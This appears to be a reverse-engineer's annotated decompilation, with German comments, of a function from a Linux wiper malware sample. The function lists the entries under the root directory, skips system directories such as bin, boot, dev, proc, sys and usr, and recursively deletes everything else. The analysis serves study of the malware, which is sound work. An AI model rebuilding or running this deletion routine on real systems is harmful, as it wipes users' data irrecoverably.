/*
Die funktion lists alle Einträge im Verzsichnis / und Speichert diese. 
Danach verifiziert es fpr ake, dass sie nicht betstimmte Verzeichnisse sind und startet für alle die es nicht sind 
einen Iterativen löschprozess
*/
void FUN_EinträgeVonRootListenSpeichernLöschenWasNichtSpeziefischesDirectory(void)

{
  uint *puVar1_returnWertVonFUN;
  int *piVar1;
  int iVar2;
  byte *pbVar3;
  undefined4 uVar4;
  int in_a3;
  byte *pbVar5;
  undefined1 ZielVonSpeicherkopielocal_18;
  undefined1 local_10f [255];
  
  pbVar3 = (byte *)0x0;
  uVar4 = 0x100;
  FUN_Memcopy_Zieladresse_GeschreibenerWert_Groesse_((uint *)&ZielVonSpeicherkopielocal_18,0,0x100);
  ZielVonSpeicherkopielocal_18 = 0x2f;
  local_10f[0] = 0;
  puVar1_returnWertVonFUN =
       FUN_DirectoryMitReadWriteÖffnenUndErfolgVerifizieren 
                 (&DAT_00404638__root_,pbVar3,uVar4,in_a3); // Verifiziert, dass Verzeichnisse geöffnet werden können
  if (puVar1_returnWertVonFUN != (uint *)0x0) {
    while( true ) {
      piVar1 = FUN_DurchVerzeichnisIterieren(puVar1_returnWertVonFUN,pbVar3,uVar4,in_a3); //iteriert durch Verzeichnis, springt von einem Eintrag zum nächsten
      pbVar5 = (byte *)((int)piVar1 + 0xb);
      if (piVar1 == (int *)0x0) break;
      pbVar3 = &DAT_Punkt;
      iVar2 = FUN_SpeicherVergleich(pbVar5,&DAT_Punkt); //überprüfen, dass nicht .
      if (iVar2 != 0) {
        pbVar3 = &DAT_PunktPunkt;
        iVar2 = FUN_SpeicherVergleich(pbVar5,&DAT_PunktPunkt); //überprüfen, dass nicht ..
        if (iVar2 != 0) {
          pbVar3 = &DAT_bin;
          iVar2 = FUN_SpeicherVergleich(pbVar5,&DAT_bin); //überprüfen, dass nicht bin
          if (iVar2 != 0) {
            pbVar3 = (byte *)0x4046a8;
            iVar2 = FUN_SpeicherVergleich(pbVar5,(byte *)0x4046a8); // Überprüft, dass nicht boot
            if (iVar2 != 0) {
              pbVar3 = &DAT_dev;
              iVar2 = FUN_SpeicherVergleich(pbVar5,&DAT_dev); //überprüfen, dass nicht dev
              if (iVar2 != 0) {
                pbVar3 = &DAT_lib;
                uVar4 = 3;
                iVar2 = FUN_Memcompare(pbVar5,&DAT_lib,3); //überprüfen, dass nicht lib
                if (iVar2 != 0) {
                  pbVar3 = &DAT_proc;
                  iVar2 = FUN_SpeicherVergleich(pbVar5,&DAT_proc); //überprüfen, dass nicht proc
                  if (iVar2 != 0) {
                    pbVar3 = &DAT_sbin;
                    iVar2 = FUN_SpeicherVergleich(pbVar5,&DAT_sbin); //überprüfen, dass nicht sbin
                    if (iVar2 != 0) {
                      pbVar3 = &DAT_sys;
                      iVar2 = FUN_SpeicherVergleich(pbVar5,&DAT_sys); //überprüfen, dass nicht sys
                      if ((iVar2 != 0) &&
                         (iVar2 = FUN_SpeicherVergleich(pbVar5,&DAT_usr), pbVar3 = pbVar5, //überprüfen, dass nicht usr
                         iVar2 != 0)) {
                        uVar4 = 0xfd;
                        FUN_memcopyMitCheckAufNullbytes((int)local_10f,(char *)pbVar5,0xfd); //Kopiert name bis Nullbyte erreicht ist, 
                        FUN_iterativesLoeschen(&ZielVonSpeicherkopielocal_18,pbVar5,uVar4,in_a3); //startet iteratives Löschen von allen Inhalten
                        pbVar3 = pbVar5;
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
    FUN_SpeichercheckenundSonstSchliesen((int *)puVar1_returnWertVonFUN);
  }
  return;
}

